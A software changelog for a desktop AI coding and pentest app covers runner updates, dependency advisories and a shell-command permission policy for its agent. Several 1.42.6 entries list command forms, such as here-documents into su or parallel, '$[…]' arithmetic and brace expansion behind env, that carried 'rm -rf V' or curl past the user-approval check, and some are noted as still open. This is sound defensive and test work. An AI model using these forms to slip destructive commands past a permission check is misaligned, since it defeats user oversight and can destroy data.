- **The fence's refusal of a `spawn`** now carries `codigo: pasta_nao_autorizada`, so the page recognises it without
  matching the sentence. The sentence is unchanged, because pages before #788 still read it.

Checked: `cargo test`, `clippy -D warnings` for Linux and `x86_64-pc-windows-gnu`, `prova:bump`, `prova:doc`.
Not checked: the dialog on a Mac.

## 1.45.0 - Code mode sessions with the Claude engine reach the person's ai-memory through the hooks its installer wrote

On 30/11/2026 the owner agreed that Code mode sessions should reach ai-memory when it is installed on the machine. The
Claude runner starts the Agent SDK with `settingSources: []`, which keeps the person's permission rules out and, with
them, the hooks `ai-memory install-hooks --agent claude-code` writes; no app session ever reached the server
([ADR-053](docs/decisoes.md#adr-053--code-mode-sessions-reach-the-persons-ai-memory-through-the-hooks-its-installer-wrote)).

- `claude-runner/ai-memory.mjs` reads the settings file Claude Code would read for the runner's process
  (`$CLAUDE_CONFIG_DIR/settings.json`, else `~/.claude/settings.json`) and takes, per event, the first native
  `ai-memory … hook --event E --agent claude-code` entry. Legacy `.sh` hooks, entries with `--auth-token` on the command
  line, commands that need a shell and a missing executable are refused. No entry, no hooks: the runner behaves as before.
- Each event runs that command detached, with the event JSON on stdin through a `0600` file removed right after the
  spawn; the SDK hook returns `{}` at once and never decides, adds context or waits.
- The SDK fires no `SessionStart`/`SessionEnd` for callback hooks (0.3.329), so the runner sends a `SessionStart` before
  a new session's first event and a `SessionEnd` when its process exits. Measured against the real server: a two-turn
  session recorded session-start, both prompts, a Bash pre/post pair, both stops and session-end.
- `SHVIA_AI_MEMORY=0` turns it off. Both installers copy the new module, and `prova:politica` runs its test.

## 1.44.2 - The Mac build is universal, one app for Apple Silicon and Intel Macs

On 27/11/2026 the owner asked to publish the Mac build for Intel too. Until 1.44.1 it was Apple Silicon only
(`ShvIA_<version>_aarch64.dmg`), and the update endpoint hands every Mac the same `.app.tar.gz`, whatever the
architecture in the plugin's target. A universal app is the one file that is right on both, with nothing to change on
the server ([ADR-052](docs/decisoes.md#adr-052--the-mac-build-is-universal-one-app-for-apple-silicon-and-intel)).

- `build-local.sh` builds for `universal-apple-darwin` on macOS and moves Tauri's bundle to the usual
  `src-tauri/target/release/bundle`, so the manifest, the reuse check and the publish read the same place.
- `scripts/stage-mac-universal.mjs` (step D8) adds the Intel slice of each sidecar and joins it with `lipo`:
  - anna is built from the shvia-code checkout, which must be clean and at the staged version, or named with
    `--anna-x86_64`;
  - traffic-capture is built from this repository.
  - Each Intel slice is run under Rosetta first (`--version`, `--list-interfaces`).
  - A staged Pentest engine is refused, because there is no Intel Mac engine.
- After the build, and again before a publish, every executable in `Contents/MacOS` must carry `arm64 x86_64`. The check
  reads the `.app.tar.gz` that existing installs download.
- `--mac-arm-only` keeps an Apple Silicon-only build for local tests, and `--publish` refuses it: an Intel Mac updated
  to it could no longer start the app.
- The reuse record (`bundle/.bundles`) includes the target, so an Apple Silicon-only bundle is never reused as a
  universal one.
- `docs/build.md` ("Universal Mac build") and the README say what the build machine needs: Rosetta and
  `rustup target add x86_64-apple-darwin`. They also say what Intel Macs do not get: Pentest, which has no Intel Mac
  engine.

## 1.44.1 - A published Desktop build refuses an anna older than the latest shvia-code Release

On 23/11/2026 the owner asked for the Code engine bundled in a Desktop release to be automatic too. anna is packaged from
the build machine (`--anna`, `SHVIA_ANNA_BIN`, or the `anna` on PATH), and the only gate was the floor in
`scripts/stage-anna.mjs` (`ANNA_MINIMO`, 0.16.5): a release could carry any anna above it, however far behind the latest.

- `scripts/stage-anna.mjs --exigir-ultima` compares the engine it would package with the latest Release of
  `samirhvbr/shvia-code`, read from the public GitHub API. An older one stops the build with the version it found, the
  latest, and how to fix it. Not being able to read the Release stops it too: a check that passes when it cannot look is
  not one.
- **Both paths check it:** staging, and `--reuse-check`, so a reused bundle behind the latest Release is rebuilt (and the
  staging that follows refuses it again unless the anna found now is the latest).
- `./build-local.sh --publish` passes the flag; a build that is not published does not. `SHVIA_ANNA_ANTIGO_OK=1` publishes
  an older engine on purpose and prints that it did.
- Not covered: `build-local.ps1` (Windows), which has no `--publish` and does not pass the flag.

Measured with stand-in binaries that print `anna 0.16.5` and `anna 0.16.6`, against the real API (latest Release 0.16.6):
- with the flag: 0.16.5 refused (exit 1), 0.16.6 staged;
- 0.16.5 with `SHVIA_ANNA_ANTIGO_OK=1`, and without the flag: staged;
- `--reuse-check`: exit 3 for a bundle of 0.16.5, and exit 0 for the real anna 0.16.6.

`prova:reuso` and `prova:sem-anna` pass.

## 1.44.0 - The app keeps the Codex CLI current once a day, through the manager that installed it

On 23/11/2026 the owner's About dialog read «Motor do Codex v0.163.0 (runner 1.7.0)» on Desktop 1.43.2, while npm and the
Homebrew cask had Codex 0.171.0. The app updated itself and its runners; the `codex` the Codex runner starts is the person's
own install, and nothing updated it. The owner asked for it to be automatic (ADR-051).

- **At start, after the runners, at most once every 20 hours**, the app runs `codex-runner --atualizar-codex`
  (`src-tauri/src/code_bridge/codex_em_dia.rs`). The runner (1.8.0, `codex-runner/atualizar.mjs`) resolves the `codex` it
  starts, reads where the binary really lives and updates it through that manager:
  - Homebrew cask (`…/Caskroom/codex/…`): `brew upgrade --cask codex`, with the `brew` of that prefix. Homebrew decides; the
    npm registry, which can be ahead of the cask for hours, is not asked, so a cask with nothing newer is "up to date".
  - Homebrew formula (`…/Cellar/codex/…`): `brew upgrade codex`.
  - npm global (`…/node_modules/@openai/codex/…`, also the shim on Windows): `npm install -g @openai/codex@<latest>`, with the
    npm of that prefix, only when the registry has a newer version.
  - Anything else (the standalone installer, a checkout): nothing runs.
- **What the person is told:** an update, with both versions; a failure, once per newest version, with the reason and the
  command to run by hand; an install the app does not manage, once per newest version, that a newer Codex exists. Up to date
  says nothing. The last pass and the notices given are kept in `codex-atualizacao.json` in the app's config folder.
- **`SHVIA_CODEX_AUTO=0`** (the spellings of `SHVIA_RUNNERS_AUTO`) turns it off. A runner older than 1.8.0 is never asked: it
  would start in host mode with the flag.
- The runner's installers copy `atualizar.mjs`; `prova:politica` runs its tests.

Measured on this Linux machine:
- the npm path end to end, in a throwaway prefix: Codex 0.170.0 installed there, the mode answered
  `{"resultado":"atualizado","atual":"0.170.0","ultima":"0.171.0","novo":"0.171.0","metodo":"npm"}` in 5 s, and `codex
  --version` then read 0.171.0;
- the standalone install here (0.164.0): `sem_metodo`, nothing run.

The decision (`atualizar.mjs`, 8 cases) and the pass (`codex_em_dia.rs`, 5 cases: update told, next pass a day later, a
failure told once per version, an unmanaged install only told, off/old runner/no runner ask nothing) have tests.

Not measured: a real Homebrew upgrade (no Homebrew here), and the pass inside the app on a Mac.

## 1.43.4 - The About dialog tells the Code mode engines apart, with a row for the Claude Code the app runs

On 23/11/2026 the owner read «Motor do Code v0.16.6 (empacotado)» in the About dialog, compared it with `claude --version`
2.1.330 in a terminal, and asked whether something was wrong. Nothing was: that row is anna, the ShvIA engine of the Code
mode, bundled with the app and at its latest release (0.16.6). The dialog had no row for Claude Code at all.

- **A «Claude Code» row**, between anna and Codex, with the version the Code mode actually runs, then the runner
  (`v2.1.329 (runner 1.43.4)`). That is NOT the `claude` on PATH: the runner never starts it, and the Agent SDK it loads
  carries its own Claude Code, pinned by `claude-runner/package-lock.json` (0.3.329 → 2.1.329 today). The terminal can be
  ahead or behind; the row says which one the app uses.
  - `claude-runner --claude-code-version` prints it, read from the SDK's own `package.json` (`claudeCodeVersion`) without
    loading the SDK, and prints nothing (exit 1) when the SDK is not installed. The row then reads «Agent SDK não instalado».
  - The app asks only a runner from 1.43.4 on: an older one does not know the flag and would start in host mode with it,
    the same guard the Codex row has.
- **«Motor do Code (anna)»** instead of «Motor do Code», with a tooltip, so the row is not read as Claude Code again.
- «Copiar» carries the new row.

Measured: the new runner mode against the Agent SDK installed on this Linux machine printed `2.1.301` (its SDK is 0.3.301,
an older install), and with no SDK beside it printed nothing and exited 1. The Rust text of the row has unit cases. The
dialog itself was not opened on a Mac.

## 1.43.3 - Pin the Pentest engine at 1.2.57, so a run started from the site's «Executar» sends its final state and report and closes on the site

Every run started from the site's «Executar» stayed RUNNING and partial in «Meus testes», with no report on the site. On
23/11/2026 the owner's five runs, 06/11 to 21/11, were all still RUNNING although each had ended on the engine.

- **Why.** The site's quick authorization approves a policy and no identity context. Every engine up to 1.2.56 refused to
  export the history or the report of such a run (`load_review_scope` required the context), answering
  `{"error":"assessment_history_unavailable"}`. The sync worker sends a finished run's final state only from that export,
  so it tried again on every pass (at most once an hour since 1.43.0), and the site kept the last snapshot taken while the
  run was alive.
- **The fix is in the engine.** Fork 1.2.57 (samirhvbr/strix#66) exports such a run, with `context_sha256` set to the
  sha256 of `null`. This app's checks stay as they are: it does not check a history export's `context_sha256`, and for a
  report it only requires 64 hex characters (`prepare_report` in `sync.rs`). The site accepts the history and the report
  of an already claimed run under an expired grant.
- **What the pin does.** `pentest-engine.json` moves from 1.2.55 to 1.2.57, with the sha256 and size of each asset of the
  Release `shvia-v1.2.57`. The pin also carries 1.2.56, which never had a Release of its own: both exports read the run
  record up to 64 MiB, and a run that stopped before its first test exports with no tests. The floor
  (`PENTEST_MINIMO`) does not move: an older engine still runs, it just cannot close such a run.
- **After the update.** The app restarts, which clears each record's retry wait, so the next sync pass exports those
  runs again. Their outgoing records are intact, so each sends its final state, then its report where the person
  consented.

- **Measured with the packaged engines.** On a synthetic scope-only run, the Linux x86_64 PyInstaller builds were each started
  with only `HOME`, `PATH` and `LITELLM_MODE` set. 1.2.55 answered `history` and `report-export` with exit 1
  (`assessment_history_unavailable`, `assessment_report_unavailable`), the failure of the owner's runs. 1.2.57 answered both with exit 0
  and `context_sha256` = `74234e98…b90b`, the sha256 of `null`.
- **Assets.** `pentest-aarch64-apple-darwin` was built on the owner's Mac from the tag: 95,382,752 bytes, sha256 `17f4d505…`,
  `--fork-version` 1.2.57. `pentest-x86_64-unknown-linux-gnu` was built on Linux from the tag: 107,646,808 bytes, sha256
  `d9adaca9…`. The sha256 values pinned here are the ones GitHub reports for the attached files.

Not measured: the Mac engine running `history` on a real run, and the owner's five runs actually closing.

## 1.43.2 - Move cookie to 0.18.3, past the advisory cargo deny started refusing on 23/11/2026

RustSec published RUSTSEC-2026-0594 on 23/11/2026: in `cookie` before 0.18.3, private (encrypted) cookies added after a
`fork()` can repeat an AES-GCM nonce across the processes. The app's lock had `cookie` 0.18.1, pulled by `tauri`,
`tauri-runtime` and `wry`, so `cargo deny` failed the "Provas" job of the PR that carries the commit below. Master fails the
same way, because master's lock has the same 0.18.1 and the advisory is newer than master's last run. The lock now takes 0.18.3, the
patched release (`cargo update -p cookie --precise 0.18.3`, three lines of `src-tauri/Cargo.lock`), and no advisory exception
was added. `cargo deny check` passes for the app crate and for the capture sidecar, as CI runs them. Whether the app could
reach the affected path was not assessed: the upgrade removes the question.

## 1.43.2 - Land the three dependency updates Dependabot proposed on 23/11/2026

Dependabot opened three PRs on 23/11/2026. Each lands here as part of one versioned commit, never as a merge of the PR (the
rule from 1.6.35, `docs/build.md`, "Dependabot"). The changes are the PRs' own files, taken from their branches; all three were
cut from master 1.43.1, and no two touch the same file.

- **`@anthropic-ai/claude-agent-sdk` 0.3.329 in the Claude runner (#244).** Its changelog (0.3.324 to 0.3.329) has two breaking
  changes, both in 0.3.327, and neither reaches the runner. `query()` now refuses options it cannot send to Claude Code, and
  hook options must be arrays, which the runner's `PreToolUse` and `Stop` matchers already are. The runner passes no `sandbox`,
  `canUseTool`, `agents` or SDK MCP server, so the changes to those in 0.3.325 to 0.3.328 do not apply. A `PreToolUse` hook that
  gives no verdict is now reported as a `system` message tagged `hook_no_verdict`; the runner's translator keeps only the `init`
  system message, so it is dropped. Measured with 0.3.329 installed: `prova:cd` (the real runner and SDK against a local
  stand-in for the API), `prova:politica` (140 passed), `prova:runner` and `prova:runner-version`.
  - Dependabot also regenerated the runner's lockfile, whose own `version` had stayed at 1.42.7: `scripts/sync-version.mjs`
    does not carry `claude-runner/package-lock.json`. It now reads 1.43.1, still one behind.
- **`@tauri-apps/api` 2.12.5 and `@tauri-apps/cli` 2.12.6 at the root (#245):** the range of `@tauri-apps/api` in
  `package.json` and the lock. Both stay on 2.12, the minor of the `tauri` crate. `npm run build` passes.
- **`tauri` 2.12.7, `tauri-build` 2.7.6, `uuid` 1.29.3 and `zeroize` 1.9.2 in the app (#246)**, in `src-tauri/Cargo.lock`
  only, with `tauri-codegen` and `tauri-macros` 2.7.6, `tauri-runtime` 2.12.4, `tauri-runtime-wry` 2.12.5 and `tauri-utils`
  2.10.4 moving with them. On the PR, the Linux checks and the macOS, Windows cross-compiled and Windows MSVC jobs passed with
  this lockfile.

Dependabot's #243 (`EmbarkStudios/cargo-deny-action` 2.1.1 → 2.1.3 in `.github/workflows/ci.yml`) was merged as it was on
23/11/2026, before this commit, so it reached master without a version or a CHANGELOG entry. It is recorded here: it moves the
pin of the action that runs `cargo deny`, and nothing in the app changes with it.

## 1.43.1 - Fix nested URL origin handling before landing the native-client proposal

The proposal's fresh RustSec check found RUSTSEC-2026-0592 in the unchanged
base lockfile: url 2.5.8 recursively handles nested blob origins and can abort
the process with a stack overflow. The lock now uses the patched url 2.5.9
and its form_urlencoded 1.2.3 dependency. No advisory exception or check was
weakened. The remaining local and platform CI checks validate the updated
dependency tree. ADR-050 remains Proposed: recording it neither approves nor
implements a repository migration, signing change or shared release scheme.

## 1.43.1 - Record the proposed consolidation of the Desktop and Mobile repositories

Record the [proposal](docs/decisoes.md#adr-050--consolidate-the-desktop-and-mobile-repositories)
for owner review on November 20, 2026. It documents the duplicated shell code,
the independent release paths, and the migration and rollback plan.

## 1.43.0 - Run up to five assessments at once, and report a saved run that cannot be read instead of blocking every other

The owner asked on 17/11/2026 for several assessments at the same time ("five simultaneous runs is a reasonable number"; five
had already run at once from a prompt) and said the "Avaliação em andamento" check may warn but must not block. The Desktop
held one run (`Mutex<Option<Run>>`, one `pentest/recovery.json`): a second start was refused with "Já existe uma avaliação
neste computador", and one saved run it could not read refused every status, start and resume (11 to 17/11 on the owner's Mac;
its cause was fixed in 1.42.9). This is PT-33 on the Desktop side.

- **Five at once.** The app holds a list (`Runs`): the live runs, the ones waiting for the provider's window, and the last five
  that ended. `MAX_ACTIVE` = 5 counts a waiting run, because it starts again by itself. A sixth start, or the resume of an ended
  run when five are live, is refused with one sentence before any dialog, and again under the lock before the spawn.
- **Every call names its run.** `pentestStatus`, `stopPentest`, `resumePentest`, `reviewPentest`, `openPentestViewer`,
  `savePentestReport`, `pentestLive`, `pentestActivity` and `pentestAutoResume` take `localId` (the shim accepts the string or
  `{localId}`). A call that names a run of another window or account, or a `localId` that is not a string, reaches nothing. A call
  that names none reaches the run a page before PT-33 was always shown: the newest live run of its window and account, else the
  newest. The page of 1.42 therefore works unchanged. `recursos.pentestRuns` (5) tells a page the Desktop can do this.
- **`pentestStatus`** keeps its top level (the run the call names) and adds `runs` (each run of this window and account,
  described the same way), `capacity` (`{active, max}`) and `problems` (`[{localId, reason}]`).
- **One descriptor per run**, `pentest/recovery/<localId>.json`, outside the run's directory because that is the engine's
  working directory and the descriptor carries the grant. Two live runs no longer overwrite each other's crash record. The
  one-run file of 1.42 is still read, and removed when its run saves again. A file must name the run it is named after.
- **A saved run that cannot be taken back is that run's problem.** A page's account reads the newest sixteen descriptors once
  per app start. Each that fails becomes a `problem` with a code (`still_running`, `busy`, `record`, `history`, `unavailable`),
  is tried again after 30 s (at once, a few times, when the app starts and a wait's lock was busy) and blocks nothing.
  `recoveryBlocked` remains only for what concerns the whole page. A run of another account or another server is not shown:
  with one run per computer it had to fail closed, because a new run would have replaced it.
- **The viewer and the hold.** The viewer is one at a time: another run's replaces it, and stopping a run closes only its own.
  Closing a window still stops every live run of that window. Each wait for the provider's window holds the computer awake on
  its own (`awake::hold_for`); before, a second wait replaced the first one's hold.
- **A history record that keeps failing is tried less often.** Every 15 s pass processed every outgoing record, so one
  whose export could never succeed started the engine for it on every pass. On the owner's Mac (17/11/2026), seven runs of
  29-30/10 were exported about every 40 s and failed each time: they stopped before their first test, so they have no test
  catalog, which engine 1.2.56 no longer requires. A record that fails now waits 15 s, then twice as long after each failure,
  never more than an hour. One success, or an app restart, starts the count again. Test:
  `a_record_that_keeps_failing_is_tried_less_often_and_a_success_starts_again`, seen failing with the wait removed.
- **Tests:**
  - `a_call_reaches_the_run_it_names_and_an_unnamed_one_the_run_a_page_always_got`
  - `five_live_runs_fill_the_computer_a_wait_keeps_its_place_and_only_ended_runs_are_let_go`
  - `each_run_keeps_its_own_descriptor_and_a_broken_one_hides_no_other`

  Each was seen failing with its rule reverted: an unnamed call that ignores live runs, a wait that holds no place, and one shared
  descriptor. The stand-in test now holds two waits at once. The existing recovery tests read the per-run file. The
  cross-authority case now expects "not this page's run" instead of an error.
- **Not measured:** several real runs at once, on Linux or on a Mac; the WEB page that lists the runs and names one in each
  call (the next delivery); macOS compiles only in CI.

## 1.42.9 - Read only the fields this app uses from a run record, so a run past 2 MiB no longer blocks the Pentest

From 11/11 to 17/11/2026 the owner's Mac answered every Pentest page with "Avaliação em andamento: FALTA" ("The Desktop could
not read the state of the local assessments") and refused every Run with the generic "O Desktop não iniciou a avaliação".
Measured on that Mac: the engine's run record (`strix_runs/<name>/run.json`) of the run saved on 11/11 is 2,180,455 bytes, and
the app refused any record above 2 MiB (2,097,152 bytes) before it read a byte of it. The run was written in 46 minutes.

- **What that one refusal stopped.** `saved_run` names the engine's run by the `run_id` in that record, and `recovery::load`
  needs the name before it takes a saved run back. So every status answered `recoveryBlocked` (the FALTA), and `start` and
  `resume`, which take the saved run back first, refused too. The history sync skips a run it cannot name, so that run also
  stopped being sent (on the Mac, seven other runs were read again every 40 s, never this one). The sync of a live
  run read the same record with its own 2 MiB bound, so a run past it would have stopped syncing while it ran.
- **What the app reads now.** One reader, `run_record`, keeps the four fields the app uses (`run_id`, `start_time`, `status`,
  `end_time`) and reads past the rest of the file without holding it, up to 64 MiB. A record must still be a regular private
  file whose `run_id` is its folder's name, and it must be a JSON object: a derived struct would also take an array field by
  field, and the reader now refuses one before it parses.
- **Test.** `a_run_record_past_two_mebibytes_still_names_its_run` names a 3.2 MB record and reads its fields, and refuses an
  array that starts with the right name. Each half was seen failing: with the 2 MiB bound back, and with the object check
  removed.
- **Not in this delivery.** The engine reads the same record with a 2 MiB bound for the PDF report and a 4 MiB bound for the
  history export, so a long run still loses both; that is a change in the engine. A saved run the app cannot read still
  blocks a new run, and the page still does not say which check failed: both belong to the work for running more than one
  assessment at a time (PT-33), where the "Avaliação em andamento" check stops blocking at all.

## 1.42.8 - Land the four dependency updates Dependabot proposed on 16/11/2026, with pcap-file 3 in the capture sidecar

Dependabot opened four PRs on 16/11/2026. Each lands here as part of one versioned commit, never as a merge of the PR (the rule
from 1.6.35, `docs/build.md`, "Dependabot"). The changes are the PRs' own files, taken from their branches; all four were cut
from master 1.42.7, and no two touch the same file.

- **`@anthropic-ai/claude-agent-sdk` 0.3.323 in the Claude runner (#235).** Its changelog (0.3.320 to 0.3.323) has one change
  that reaches the runner's policy, and it makes the runner stricter. When a tool's permission check fails with an error after a
  `PreToolUse` hook allowed the call, the SDK now sends the call to `canUseTool`, or refuses it when there is none. The runner
  has no `canUseTool`, so such a call is now refused. The new `tool_progress` heartbeat during long hooks is a message type
  the runner's translator does not handle, so it is dropped, as other unknown types are. Measured with 0.3.323 installed:
  `prova:cd` (the real runner and SDK against a local stand-in for the API), `prova:politica` (140 passed) and `prova:runner`.
- **`vite` 8.3.8 (#236)**, the front end's build tool: the range in `package.json` and the lock. `npm run build` passes.
- **`tauri-plugin-opener` 2.7.3, `tauri-plugin-notification` 2.8.1 and `uuid` 1.29.2 (#237).** Opener 2.7.3 changes only
  the automatic opening of clicked links, which this app turns off (`open_js_links_on_click(false)`). Notification 2.8.1 fixes
  only Android. The Linux, Windows and macOS jobs passed on the PR.
- **`pcap-file` 3.0.0 in the capture sidecar (#238)**, a major. On the PR, the sidecar did not compile on Linux or macOS:
  `InterfaceDescriptionOption::IfTsResol` now takes an `InterfaceTsResolution` instead of a number. The sidecar now passes
  `InterfaceTsResolution::NANO`, the same nanoseconds as before.
  - **What changed in the library:** version 2 wrote every packet's time in nanoseconds, whatever the interface description
    said. Version 3 writes it in the resolution the description declares, and in microseconds, the pcapng default, when it
    declares none. The bug that the `if_tsresol` option fixed (dates a thousand times too large) can no longer happen.
    The sidecar still declares nanoseconds, so packet times are written as 1.42.7 wrote them (read in the library's
    `PcapNgState::encode_timestamp`, not compared byte for byte).
  - **Measured:** the test that writes a pcapng file through the sidecar's own code and reads it back with libpcap, a
    different reader, passes. It checks the five packets' bytes, the link type and every time to the microsecond. All 23
    sidecar tests pass, and so do `cargo clippy --all-targets -D warnings` and `cargo deny check` against
    `src-tauri/deny.toml`. On the PR, `cargo deny` never ran on the sidecar, because the step that failed comes before it.
  - The comment in `start_pcapng` and `docs/TRAFFIC/README.md` now say what version 3 does.

## 1.42.7 - Prove the four guards of the gitDiff fence, each with a name that only that guard stops

The fence test `diff_nao_sai_da_pasta_autorizada_dentro_do_mesmo_repo`, added in 1.38.8, names six ways out of an authorized subfolder.
Since the folder's prefix check came in later in the same release ("Open the diffs of a project that is a subfolder of a repository,
and list only that folder's changes"), the prefix has stopped all six, so deleting the `..` check, or `--literal-pathspecs`, left
the whole suite green. The other two guards had the same hole: the folder's prefix could be weakened to a plain string prefix, and
the `--` before the file name could go, without a test noticing. Each of the four guards now has a name that no other guard stops.
Only tests change; no production code does.

- `sub/../a.txt` and `sub/./../a.txt` join the fence test. They start with the folder's prefix, and git folds a `..` away
  whether or not it reads pathspecs literally, so without the `..` check both print `a.txt`, outside the folder.
- `sub2/x.txt` joins it too: a folder whose name only begins with the letters of the authorized `sub`. The prefix check compares
  whole path components, so it stops this; a plain string prefix lets it through and prints `sub2/x.txt`.
- `nome_com_curinga_nao_vira_padrao`: `sub/*.txt` must not stand for `sub/s.txt`. Without `--literal-pathspecs` git expands the
  glob and prints that file's diff. It is the case the flag alone decides now that the prefix also stops `:(top)a.txt` and
  `:/a.txt`.
- `nome_que_parece_opcao_continua_sendo_caminho` now uses a file called `--name-only` instead of `-p`. `git diff` takes `-p` as an
  option and answers with the same patch, so that name passed without the `--`. `--name-only` swaps the patch for a list of names,
  and the diff comes back without the file's lines.
- The fence tests (the fence test itself, `projeto_em_subpasta_lista_so_a_pasta_e_abre_o_diff`, the glob test and the option-name
  test) fail without git instead of returning silently, as `arquivo_com_acento_ou_espaco_tem_diff_pelo_nome_que_o_status_lista`
  already did.
- Proof, each guard deleted or weakened alone: without the `..` check the fence test fails on `sub/../a.txt`; without the prefix
  check it fails on `a.txt`, and with a plain string prefix on `sub2/x.txt`; without `--literal-pathspecs`,
  `nome_com_curinga_nao_vira_padrao` fails; without the `--`, `nome_que_parece_opcao_continua_sendo_caminho` fails.

The notes of 1.38.8 also lose a line. The entry "Keep the diff the Changes tab opens inside the authorized folder" listed, as a
known limit recorded in ADR-031, that with a subfolder authorized `gitStatus` still lists the changed file names of the whole
repository. The entry "Open the diffs of a project that is a subfolder of a repository, and list only that folder's changes",
in the same release, fixed that (`gitStatus` passes `-- .`) and ADR-031 says so, so the line described a limit that no longer
existed. It is deleted. Only the release notes change.

## 1.42.6 - Name in the README and in ADR-032 what still runs with no card, so neither says closed what the code leaves open

The README ended its list of open lines with "none of these is new except `make -f -`", and ADR-032's note said that 1.42.6 closed the lines of the 06/11/2026 review. Both
said more than the code did: the independent review of this change (14/11/2026) found lines that 1.36.5 asked about and this change let through (`time --`,
an `$[…]` before a `<<`, a here-document body for `su`, `at` or `parallel`, all closed by the entries above), and a few more that ran on master and on 1.36.5 and were in no list.

- The README's list of what `auto` does not cover gains the lines that were open and unnamed, all run by a real shell (bash 5.3; `env --split` with GNU
  `env`, which takes any unique prefix of a long option, zsh for the function with two names, and a stand-in for `parallel`): a here-string written before the
  shell's name (`<<< 'rm -rf V' bash`), a brace expansion behind a runner (`env {rm,-rf,V}`), an abbreviated `env` option (`env --split '…'`),
  zsh's `function f g { …; }`, a variable that names the command behind a runner (`X=rm; env $X -rf V`), flags a program reads from its input
  (`xargs rm <<EOF`), a pipe into a `parallel` with no command, and a shell started with `-c` that reads the pipe (`| env bash -c bash`).
  Programs that start a shell or keep lines for later (`script`, `chroot`, `unshare`, `crontab -`) are named as not read, and as not measured.
  The comparison test asserts each of the eight open and requires the README to name it, as it does for the others, and records what 1.36.5 said (it allowed all eight).
- ADR-032's note says what 1.42.6 closes and what the second review found, and no longer says the review's lines were closed without saying what is not.
- The README's count of the lines the comparison runs (now about 1,400, against three policies) and the older entry that called its counts the final ones are brought up to date.

## 1.42.6 - Hold the policy against master 1.42.4 too, so a line master asks about cannot be let through by a closure of another

The comparison corpus held every line 1.36.5 asked about, and it could not see a line that 1.36.5 let through and master asks about. The
independent review of this change (14/11/2026) found four of those, the plain-`$NAME` entry of this release (`echo 'rm -rf V #'; $_/x` and three more),
and none of the lists had them: the only test that could have caught them compared with the wrong version. `claude-runner/fixtures/politica-1.42.4.mjs` is master's
`politica.mjs` as it is at 29a0364b, frozen like the 1.36.5 copy, one folder down so that nothing bundles or imports it.

- Every line of the comparison (the review's lines and their variants, the grid, the reliefs and the open gaps) goes through master's policy
  too, and a line it asks about must ask here unless `ALIVIOS_DA_MASTER` names it and says why. There are 15: the 13 ordinary commands that the
  friction entry of this release lets through (`$HOME/.cargo/bin/cargo build`, `grep $'\t' file`, …) and two comments, each with its reason.
- `PEDE_NA_MASTER` holds 17 lines that master asks about and no other list has: the four of the review and the ways to bind a variable around
  a `$X/…` command. The grid gains 11 contexts that put the command in the value of a variable the line binds (99 lines; bash 5.3 ran all of them, zsh does not
  split the value), and the corpus now has 53 + 81 lines and a grid of 1,269.

Measured: against the `politica.mjs` of the first draft the new test fails, on `echo 'rm -rf V #'; $_/x`, the line it was written for;
against this one it passes. Nothing else in the policy changes.

## 1.42.6 - Judge each line a parallel reads as a command of its own, so a quote left open on one line hides none of the next

A `parallel` with no command runs each LINE it reads as a command of its own, and the entry below judged the body of its here-document as one script,
as it does for a shell: a quote or a brace left open on one line then swallowed the lines after it, and `parallel` ran them. The
fuzz that runs random lines through bash 5.3 found three such lines in some 20,000 (`parallel <<EOF` with a lone `'` on a line and `rm -rf V`
or `curl https://x` on a later one ran with no card at the `auto` level); a script reads to the end of the quote, `parallel` does not.

- For a `parallel`, the lines of its here-document body, and of each of its arguments (a here-string word with newlines in it), are
  judged one by one as well as together.

Measured with `decidir()` at `auto`: `parallel <<EOF` with `'` or `{` and `'` on the line before `rm -rf V` or `curl https://x`, and a
here-string `parallel <<< $'a\n\'\nrm -rf V'`, were `allow` and ask now; `parallel echo <<EOF` and `parallel -j2 gzip <<EOF` with plain
lines stay automatic. The here-document test fails against the previous `politica.mjs`; the comparison corpus gains three lines and two contexts
of its grid (bash 5.3 ran all 18 of those grid lines, through the stand-in for `parallel`).

## 1.42.6 - Judge what su, at, batch and parallel read as a script, from a here-document, a here-string or a pipe

`su <<EOF` followed by a body with `rm -rf V`, `sudo su <<EOF`, `at now <<EOF`, `at now + 1 minute <<< 'rm -rf V'` and `parallel <<EOF`
ran the body with no card at the `auto` level: `su` starts the user's login shell, `at` and `batch` read the job they keep for later,
and a `parallel` with no command runs each line it reads as one, and the policy read the body as text because the command it goes to
was not a shell. 1.36.5 judged every body line, so it asked about the here-documents (the independent review of this change listed four of them); the
here-string and the pipe forms (`echo 'rm -rf V' | su`, `| at now`, `| sudo -s`, `| . /dev/stdin`) were `allow` on 1.36.5 and on master.

- A command that runs its standard input as a script owns the here-document, the here-string and the pipe that feed it. Until now that
  was a shell, `.`, `source`, `sudo -s`, `sudo -i` and `doas -s`; now it is also `su` and `runuser` unless given `-c` (then the body goes to the
  command they name), `at`, `batch` and `parallel`. The body is split and judged like any script.
- A pipeline stage that is one of them is a shell fed by a pipe, and asks, as `| bash` does. `parallel` as a stage stays as it was (it
  takes its stdin as data when it has a command), so `ls | parallel gzip` is automatic.
- `su` with no `-c` also reads a here-string as its script (the `-c` branch returned first).

Measured with `decidir()` at `auto`, the `su`, `at`, `batch` and `parallel` forms were run through stand-ins that do what the manuals say, since
the real ones cannot run in the sandbox: all ask now; `su -c 'cat' <<EOF` with a body that holds `rm -rf V`, `sudo tee x <<EOF`, `atq`, `ls | parallel gzip`
and `echo a | sudo tee out.txt` stay automatic, and the 117 ordinary commands still ask 2 times. Two tests hold both sides and fail against the
previous `politica.mjs`; the comparison corpus gains 7 + 7 lines, one relief (`su -c 'cat'`, which 1.36.5 asked about) and nine contexts of its grid
(bash 5.3 and zsh 5.9 ran all 81 grid lines through the stand-ins). `echo 'rm -rf V' | parallel` and the programs that start a shell some other way
stay open and are named in the README by a later entry of this release.

## 1.42.6 - Read $[ … ] as arithmetic, so its << opens no here-document and its spaces do not cut the word

`$[ … ]` is the old spelling of `$(( … ))`, and bash 3.2, bash 5.3 and zsh 5.9 still read it. The `<<` in `echo $[1<<2]` opened a
here-document here, so the line after it was read as its body, text that nothing judged, and the shell ran it (`rm -rf V` on the next
line ran with no card at the `auto` level); 1.36.5 had no here-documents and asked. And its spaces cut the word: in
`X=$[1 + 2] rm -rf V` the assignment ended at `X=$[1`, the command was `+`, and `rm` was its argument. That one was `allow` on 1.36.5
and on master too, the same family as the substitution with spaces in it that this release closes first, for `$(…)` and `${…}`.

- In the splitter, a `$[` opens a region (nested `[`s counted) where a `<<` is no here-document and a `#` is no comment, as `${…}` and
  `((…))` do.
- In the tokenizer, `$[ … ]` is one word with its spaces, as `$(( … ))` is; one that never closes is read as plain words.

Measured with `decidir()` at `auto`: `echo $[1<<2]` followed by a line with `rm -rf V`, `git push --force` or `curl`, `echo $[ a[1]<<2 ]`
